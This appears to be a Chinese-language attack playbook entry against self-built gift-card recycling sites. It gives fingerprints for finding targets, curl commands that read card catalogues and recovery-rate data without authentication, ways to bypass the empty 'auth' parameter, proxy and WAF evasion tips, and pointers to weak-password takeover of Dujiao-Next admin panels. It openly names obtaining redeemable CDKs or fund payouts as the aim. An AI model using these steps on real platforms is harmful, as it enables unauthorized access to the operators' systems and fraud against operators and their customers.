# 礼品卡回收平台（自研 nginx/PHP）卡种目录 + 回收费率配置零鉴权读取

## 适用目标 / 指纹
- 自研「收卡方」礼品卡/卡券在线核销平台；入口为静态命名 .html 但返回 JSON（nginx + PHP，伪静态路由）。
- 首页/JS 里出现 `/cardtype.html?v=1`、`/gapidata.html?v=1&auth=`、`$.post('/apimach.html',{type,card})`、`rcontrol/channel.js` 这类命名，即可按本打法打。
- 同批常见资产形态：主域（收卡站） + 同族子域直接暴露 **Dujiao-Next Admin** 后台登录 SPA（`/dj.svg`、`/assets/index-*.js`，`<title>Dujiao-Next Admin</title>`）。

## 前置条件
- 仅需 HTTPS 出网。**无需账号 / 会话 / Cookie / Token / 签名。**
- 本地有 mihomo 之类代理导致 DNS fake-ip 劫持时，务必 `--noproxy '*'` 直连，必要时 `--resolve host:443:<源站IP>`。
- 带浏览器 UA（UA 置空易被前置 WAF 拦）。

## 请求 / 命令
```bash
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0 Safari/537.36'
T=https://<域名>

# 1) 全卡种目录（卡面/图标/is_auto/状态）
curl -sS --noproxy '*' -sk -A "$UA" "$T/cardtype.html?v=1" -o ct.json; wc -c ct.json; head -c 400 ct.json

# 2) 各卡种各面值回收折扣费率（关键：auth 留空仍返回）
curl -sS --noproxy '*' -sk -A "$UA" "$T/gapidata.html?v=1&auth=" -o gp.json; wc -c gp.json; head -c 400 gp.json

# 3) 前端资源，取通道/出款链路线索
curl -sS --noproxy '*' -sk -A "$UA" "$T/rcontrol/js/channel.js" -o channel.js 2>/dev/null; grep -nE 'channel|api|pay|withdraw|rate' channel.js | head

# 4) （可选）兑换凭证格式清洗接口，仅确认存在，勿提交真实凭证
curl -sS --noproxy '*' -sk -A "$UA" -X POST "$T/apimach.html" \
 -H 'Content-Type: application/x-www-form-urlencoded' --data 'type=34&card=TEST-1234'
```

## 判据
1. `/cardtype.html?v=1` → 200，JSON `{"code":0,"msg":"","data":{...}}`，`data` 为「分类编号 → {id,title, <子编号>:{id,type,title,is_auto,...}}」结构（实测约 22.5KB，含数十卡种）。
2. `/gapidata.html?v=1&auth=` → 200，JSON `{"code":0,"time":...,"data":{分类:[{id,type,list:[{price,flv},...]}]}}`，`flv` 为折扣小数（如 `0.9580` = 95.8 折回收）。**auth 参数为空也返回 = 鉴权缺失/可绕过。**
3. `/apimach.html` POST 有回显（格式清洗逻辑），证明该接口存在，可作为后续参数面探测入口。

## 业务方向判断（重要，避免误判为资金面）
- 这类站是**收卡方**（客户提交兑换凭证 → 回收变现），不是发卡/出款方。
- 匿名可读的是「收哪些卡、什么折扣收」，**不含库存、不含已收凭证、不含出款/代付配置**。
- 若目标是「取得可兑换 CDK / 打资金下发到账」，本暴露面**零产出**，应如实记为「暴露面」而非成功。
- 不要把 `flv`（回收折扣）误当作「出款费率/通道成本」；要找出款链路须另有后台/接口（见下）。

## 失败 / 常见原因
- 返回 HTML 外壳而非 JSON：被反代/CDN 重写或走错代理 → 加 `--noproxy '*'`、`--resolve` 钉源站、带浏览器 UA。
- 401/403：目标已加 `auth` 校验或前置 WAF → 试 `auth` 传空、传 `0`、去参数三种形态，对比是否有差异（证明 param 级校验可绕过的情形）。
- 拿到的只有卡种无费率：`gapidata` 可能把费率也纳入了 auth → 换 `auth=` 空串 / `auth=null` / 省略参数逐一比对响应长度。
- Dujiao-Next 后台子域：仅 `GET /` 得登录 SPA 属「默认后台暴露」，需继续打 `/admin` 登录接口（Dcat/Dujiao 弱口令打法另见库内条目）才能谈接管。
